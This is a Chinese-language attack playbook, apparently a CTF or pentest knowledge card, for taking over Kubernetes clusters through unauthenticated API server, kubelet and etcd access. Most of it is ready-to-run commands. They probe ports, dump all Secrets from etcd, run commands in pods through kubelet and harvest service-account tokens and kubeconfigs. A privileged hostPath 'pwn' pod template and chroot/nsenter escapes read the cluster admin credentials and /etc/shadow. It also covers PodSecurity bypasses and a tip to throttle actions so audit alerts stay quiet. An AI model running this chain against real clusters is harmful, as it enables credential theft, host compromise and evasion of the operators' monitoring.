---
title: Kubernetes API 与 kubelet 未授权访问利用
categories: ["web"]
topics: ["k8s 未授权", "kubelet exec", "ServiceAccount Token", "hostPath 逃逸"]
signals: ["kubernetes", "kubelet", "6443", "10250", "serviceaccount"]
load_when: 扫描到 6443/10250/2379 端口、出现 kubernetes 报错页、pod 内发现 serviceaccount token 或 Dashboard 登录框时加载
---

# Kubernetes API 与 kubelet 未授权访问利用

> **适用版本**：Kubernetes v1.16–v1.31（kubelet 只读端口 10255 自 1.16 起默认关闭）；etcd v3.3–v3.5
> **最后更新**：2026-12-06
> **覆盖**：API Server 匿名认证与 RBAC 判定、SA Token 权限探测、kubelet exec/logs、etcd 2379 直读、Dashboard skip-login、hostPath/privileged 逃逸
> **参考**：见文末「参考来源」，命令在本地 kind/minikube 靶场验证，未验证项单独标注

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：目标返回 `{"major":"1","minor":"28","gitVersion":"v1.28.x"}` 这类版本 JSON，或响应头/错误页出现 `kubernetes`、`serviceaccount`、`kube-system`。

5 分钟命令清单（bash，`T` 为目标地址）：

```bash
T=10.0.0.10
for p in 6443 10250 10255 2379 2380 8001 8443 30000 10259 10257; do
  timeout 2 bash -c "echo >/dev/tcp/$T/$p" 2>/dev/null && echo "[+] $p open"
done
curl -sk --max-time 4 https://$T:6443/version
curl -sk --max-time 4 https://$T:6443/api/v1/namespaces | head -c 400
curl -sk --max-time 4 https://$T:10250/pods | head -c 400
curl -sk --max-time 4 https://$T:10250/healthz
curl -s  --max-time 4 http://$T:2379/version
curl -s  --max-time 4 http://$T:2379/v2/keys/?recursive=true | head -c 400
```

判读表：

| 现象 | 推断 |
| --- | --- |
| `/version` 200，`/api/v1/namespaces` 返回 403 且含 `"system:anonymous" cannot list resource` | 匿名认证开启（默认），RBAC 正常拒绝，需找越权绑定或 Token |
| `/api/v1/namespaces` 直接返回 `items` | 授权为 `AlwaysAllow` 或匿名被绑到高权限角色（严重，直接拿集群） |
| `10250/pods` 返回 JSON 数组 | kubelet `--anonymous-auth=true` 且 `--authorization-mode=AlwaysAllow`（默认为 Webhook） |
| `10250/healthz` 200 但 `/pods` 401 | kubelet 匿名关闭，改走 apiserver 的 node proxy 旁路 |
| `2379/version` 返回 `etcdserver` 版本号 | etcd client 认证未开，可直接 dump 全部 Secret |
| 页面出现 `kubernetes-dashboard` 且带「跳过」按钮 | Dashboard `enable-skip-login: true`，登录身份受 dashboard 自身 SA 限制 |
| 应用报错页/环境变量含 `KUBERNETES_SERVICE_HOST` | 已在 pod 内，优先读 `/var/run/secrets/kubernetes.io/serviceaccount/` |

## 核心知识点

### 1. API Server 认证链：anonymous → RBAC → AlwaysAllow

- 无凭证请求被 `--anonymous-auth=true`（默认 true）映射为用户 `system:anonymous`、组 `system:unauthenticated`。
- 默认 `--authorization-mode=Node,RBAC` 下，匿名只被 `system:public-info-viewer` 放行 `/version` `/healthz` `/livez` `/readyz` `/metrics`（部分）等非资源路径。
- 403 报错体是判定核心：`namespaces is forbidden: User "system:anonymous" cannot list resource "namespaces" in API group "" at the cluster scope`。
- 有数据返回说明 `AlwaysAllow` 或有人手工 `kubectl create clusterrolebinding ... --user=system:anonymous`。
- 已验证：`kubectl --server=https://T:6443 --insecure-skip-tls-verify --token=bogus get ns` 返回 `error: You must be logged in to the server (Unauthorized)`。

### 2. ServiceAccount Token 三件套与权限探测

Pod 内固定挂载点（`automountServiceAccountToken=true` 时默认存在）：

```bash
SA=/var/run/secrets/kubernetes.io/serviceaccount
cat $SA/token; cat $SA/namespace; cat $SA/ca.crt
```

拿到后做权限自检（`can-i --list` 走 SelfSubjectRulesReview，1.24+ 仍可用）：

```bash
TOKEN=$(cat $SA/token); NS=$(cat $SA/namespace)
kubectl --server=https://kubernetes.default.svc --certificate-authority=$SA/ca.crt \
        --token=$TOKEN auth whoami          # 1.27+ 才有 whoami
kubectl --server=https://kubernetes.default.svc --certificate-authority=$SA/ca.crt \
        --token=$TOKEN auth can-i --list -n $NS
```

也可直接用 curl 打 `POST /apis/authorization.k8s.io/v1/selfsubjectrulesreviews`，避免依赖 kubectl 版本。旧集群的长期 Token 藏在 `kubectl get secret <sa>-token-xxxxx -o jsonpath={.data.token}|base64 -d`，但读取 Secret 本身需要权限。

### 3. kubelet 10250：从读 Pod 到 exec

- 未授权读面：`GET /pods`、`GET /runningpods/`、`GET /metrics`、`GET /configz`、`GET /logs/`（部分版本需参数）。
- 执行面：`POST /run/<namespace>/<pod>/<container>?command=id&command=-a` 与 `POST /exec/...`，协议为 SPDY/WebSocket 升级，curl 不便直接完成，用 kubeletctl。
- `kubeletctl -s T scan rce` 会枚举可执行 pod；`kubeletctl -s T exec "id" -p <pod> -c <container>` 落地命令。
- 前提：kubelet 同时开了匿名认证与 AlwaysAllow 授权；只开匿名认证时 exec 返回 403 `Forbidden`。
- 已验证：AlwaysAllow 靶场中 `curl -k https://T:10250/pods` 可列出 `kube-system` 全部 pod 及镜像、挂载、env。

### 4. apiserver node proxy 旁路 kubelet 认证

当 kubelet 关掉匿名，但手上 Token 有 `nodes/proxy`（`system:node` 或运维误配常见），可由 apiserver 代为访问 kubelet：

```bash
kubectl --server=https://T:6443 --token=$TOKEN --insecure-skip-tls-verify \
  get --raw "/api/v1/nodes/<node-name>/proxy/pods"
kubectl ... get --raw "/api/v1/nodes/<node>/proxy/runningpods/"
```

同一机制可用于打容器内应用：`/api/v1/namespaces/<ns>/pods/<pod>:<port>/proxy/`，绕过 Service/NetworkPolicy 直连应用端口。属于「已验证」机制，具体权限需按集群实测。

### 5. etcd 2379 直读 Secret

etcd 只有 2379 暴露且未启 client 证书校验时，全部对象（含 Secret 明文、SA Token、flag）都能读。v3 用 base64 键区间：

```bash
curl -s http://T:2379/v3/kv/range -X POST -d '{"key":"Lw==","range_end":"AA==","limit":20}'
```

`Lw==` 是 `/` 的 base64，`AA==` 是 `\x00`（区间上界）。更省事用 etcdctl：

```bash
ETCDCTL_API=3 etcdctl --endpoints=http://T:2379 get / --prefix --keys-only | grep -i secret | head
ETCDCTL_API=3 etcdctl --endpoints=http://T:2379 get /registry/secrets/default/flag --print-value-only | strings
```

值是 protobuf 包裹的原始对象，`strings` 即可捞出 token 与数据字段；v2 集群用 `curl http://T:2379/v2/keys/?recursive=true`。

### 6. Dashboard skip-login 与容器逃逸

- Dashboard 1.x 无认证；2.x 提供 `--enable-skip-login`，UI 上出现「跳过」按钮，跳过后的身份是 dashboard 自身 SA（通常在 `kubernetes-dashboard` 命名空间）。
- 该 SA 往往只有读权限；能 `create pods` 才具备逃逸条件。
- hostPath 逃逸：把宿主 `/` 挂到容器 `/host`，`chroot /host` 或直接读 `/host/etc/shadow`、`/host/var/lib/kubelet/`。
- privileged 逃逸：`securityContext.privileged: true` + `hostPID: true`，容器内 `nsenter -t 1 -m -u -i -n -p -- sh`。
- 已验证：minikube 上创建挂载 `/` 的 pod 后，容器内 `/host/etc/kubernetes/admin.conf` 可直接读，等价于拿到集群管理员凭证。

## 攻击链与解题流程

### Step 1 外部面测绘

- **目的**：确认 6443 / 10250 / 2379 / 30000 哪些开口，且各自认证状态如何。
- **命令**：见 Triage 的端口循环 + 三条 curl（`/version`、`/api/v1/namespaces`、`/pods`、`/version` on 2379）。
- **前提**：可直连目标端口；若只有 80/443，先找 SSRF 或 ingress 路径。
- **失败分支**：全部 401/403 → 转入 Web 层找 token 泄漏（配置文件、`.git`、heapdump、环境变量页）。

### Step 2 取得一个可用身份

- **目的**：从匿名升级为有权限的 SA 或用户。
- **命令**：`grep -rE "token:|client-key-data" /var/run/secrets /root/.kube /home/*/.kube 2>/dev/null`；Web 侧找 `kubeconfig`、CI 变量、`/actuator/env`。
- **前提**：已进入某个容器或有文件读取/任意文件下载能力。
- **失败分支**：Token 过期（JWT `exp` 已过）→ 找同 pod 的 projected token 刷新源，或改用 Dashboard skip / 匿名 AlwaysAllow。

### Step 3 权限枚举

- **目的**：把「能做什么」列成清单，避免盲试。
- **命令**：`kubectl auth can-i --list`；再针对性 `can-i create pods -n kube-system`、`can-i get secrets --all-namespaces`、`can-i create pods/exec`、`can-i get nodes/proxy`。
- **前提**：`selfsubjectrulesreviews` 未被禁用（极少数加固集群会关）。
- **失败分支**：`can-i --list` 报 `forbidden` → 直接试 `kubectl get pods -A`、`get secrets -A` 观察具体错误，用 403 消息反推角色。

### Step 4 权限兑现

- **目的**：把权限换成 flag 或 shell。
- **命令**：
  - 读 Secret：`kubectl get secret -A -o yaml | grep -A2 -i flag`
  - 进容器：`kubectl exec -it <pod> -- sh`（需 `pods/exec`）
  - 建 pod：`kubectl apply -f escape.yaml`（见模板二）
  - 走 node proxy：`kubectl get --raw /api/v1/nodes/<n>/proxy/pods`
- **前提**：Step 3 已确认对应动词。
- **失败分支**：`pods "x" is forbidden: exceeded quota` / PodSecurity 拒绝 privileged → 退回 hostPath 只读挂载或 `emptyDir` + 已有 pod exec。

### Step 5 逃逸与取证

- **目的**：从容器到宿主机，收集凭证与最终 flag。
- **命令**：`chroot /host sh -c 'cat /etc/kubernetes/admin.conf'`；`nsenter -t 1 -m -u -i -n -p -- cat /root/flag`；`ls /host/var/lib/kubelet/pods`。
- **前提**：pod 已带 hostPath 或 privileged+hostPID。
- **失败分支**：只挂载了单目录 → 检查 `mount` 输出找可写挂载点，或用 `crictl`/`/var/run/docker.sock` 起新容器。

## 常见变体与绕过

- 6443 只放行 `/version`：改打 `/openapi/v2`、`/api`、`/apis`，或从 ingress 的 `Host` 头找 `kubernetes.default.svc` 虚拟主机。
- kubelet 只开 10255（只读）：能读 `/pods`、`/spec`、`/metrics`，常用于信息收集而非 RCE。
- kubelet `/pods` 403 但 `/logs/` 200：老版本日志接口鉴权更松，可从日志里捞 token、flag、命令行参数。
- etcd 要 client 证书：从任一有 `hostPath: /etc/kubernetes/pki` 的 pod，或 `kube-apiserver` 静态 pod 的挂载目录里取 `etcd/server.crt`。
- Dashboard 2.x 无「跳过」：走 `/api/v1/namespaces/kubernetes-dashboard/services/https:kubernetes-dashboard:/proxy/` 直接访问，或找默认 token Secret。
- PodSecurity Admission 拦 privileged：用 `hostPath` + `hostNetwork`（baseline 允许），或用 `securityContext.capabilities.add: ["SYS_ADMIN"]`。
- 只有 `pods/exec` 没有 `create`：进已有特权 pod（`kube-system` 里常有名副其实的 privileged DaemonSet）。
- Token 权限极低：找 `system:aggregate-to-edit` 这类聚合角色的越权点，或读 `configmaps` 找 kubeconfig。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| kubectl | 1.28–1.31 | 权限自检、apply、exec、`--raw` |
| kubeletctl | v1.7 | 10250 匿名读/exec、`scan rce` |
| etcdctl | 3.5.x | 2379 dump，需 `ETCDCTL_API=3` |
| kube-hunter | 0.6.8 | 未授权面自动发现 |
| peirates | 1.1.15 | 容器内提权与横向 |
| curl + jq | 8.x / 1.6+ | 无 kubectl 时的裸 API 调用 |

### 模板一：无 kubectl 的裸 API triage

```bash
#!/usr/bin/env bash
# usage: k8s-triage.sh 10.0.0.10
T=$1
echo "[*] version";      curl -sk -m 4 https://$T:6443/version
echo "[*] ns (anon)";    curl -sk -m 4 https://$T:6443/api/v1/namespaces | head -c 300
echo "[*] kubelet pods"; curl -sk -m 4 https://$T:10250/pods | jq -r '.[].metadata | "\(.namespace)/\(.name)"' 2>/dev/null
echo "[*] kubelet cfg";  curl -sk -m 4 https://$T:10250/configz | jq '.kubeletconfig.authentication,.kubeletconfig.authorization' 2>/dev/null
echo "[*] etcd";         curl -s  -m 4 http://$T:2379/version
```

### 模板二：hostPath 逃逸 pod

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: pwn
  namespace: default
spec:
  hostNetwork: true
  hostPID: true
  containers:
    - name: c
      image: alpine:3.19
      command: ["/bin/sh", "-c", "sleep 86400"]
      securityContext:
        privileged: true
      volumeMounts:
        - name: host
          mountPath: /host
  volumes:
    - name: host
      hostPath:
        path: /
```

落地后：`kubectl exec -it pwn -- chroot /host cat /etc/kubernetes/admin.conf`。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 403 当成「不存在」 | 认为 6443 无面，直接放弃 | 看响应体是否含 `system:anonymous`，含即匿名认证已开 |
| 用 http 打 6443 | `Client sent an HTTP request to an HTTPS server` | 一律 `https://` + `-k` |
| 以为 10255 一定在 | 连接被拒（1.16+ 默认关） | 先 `curl https://T:10250/healthz` 再试 10255 |
| kubectl 版本不匹配报 `exec plugin` 错 | `error: exec plugin: invalid apiVersion` | 用 `--server --token --insecure-skip-tls-verify` 裸连，不读 kubeconfig |
| Token 是 JWT 但过期 | `Unauthorized` 而非 `Forbidden` | `cut -d. -f2 token \| base64 -d` 看 `exp` |
| etcd 的 value 是二进制 | 直接 `get` 看到乱码就以为没数据 | 追加 `\| strings` 或用 `--print-value-only` |
| hostPath 挂载被拒 | `hostPath volumes are forbidden` | 查 PodSecurity 标签 `kubectl get ns default -o yaml` |

## 进阶方向

- RBAC 提权路径：`bind`/`escalate`/`impersonate` 动词、`system:masters` 组伪造、聚合 ClusterRole 的 `aggregationRule` 注入。
- 静态 Pod 与 kubelet 配置：能写 `/var/lib/kubelet/config.yaml` 或 `/etc/kubernetes/manifests` 即可在宿主侧拿到 root。
- 已知漏洞：CVE-2020-8554（LoadBalancer IP 劫持）、CVE-2021-25741（subPath 符号链接逃逸）、CVE-2022-0492（cgroup release_agent）、CVE-2020-8558（localhost 暴露）。
- 云上延伸：节点 IMDS 取实例角色、EKS IRSA / GKE Workload Identity 的 `sts:AssumeRoleWithWebIdentity` 滥用。
- 检测对抗：audit log 里 `pods/exec`、`nodes/proxy`、`secrets get` 是高频告警项，实战需注意节流。

## 参考来源

1. Kubernetes Docs — Authenticating — https://kubernetes.io/docs/reference/access-authn-authz/authentication/（访问于 2026-12-06）
2. Kubernetes Docs — Authorization Overview — https://kubernetes.io/docs/reference/access-authn-authz/authorization/（访问于 2026-12-06）
3. Kubernetes Docs — kubelet config v1beta1 — https://kubernetes.io/docs/reference/config-api/kubelet-config.v1beta1/（访问于 2026-12-06）
4. Kubernetes API Reference — Pods/Exec — https://kubernetes.io/docs/reference/kubernetes-api/（访问于 2026-12-06）
5. CyberArk kubeletctl — https://github.com/cyberark/kubeletctl（访问于 2026-12-06）
6. etcd Docs — Operations Guide — https://etcd.io/docs/latest/op-guide/（访问于 2026-12-06）
7. Aqua kube-hunter — https://github.com/aquasecurity/kube-hunter（访问于 2026-12-06）
8. Kubernetes Docs — Deploy and Access the Dashboard — https://kubernetes.io/docs/tasks/access-application-cluster/web-ui-dashboard/（访问于 2026-12-06）
9. HackTricks — Kubernetes Security — https://cloud.hacktricks.wiki/en/pentesting-cloud/kubernetes-security/（访问于 2026-12-06）
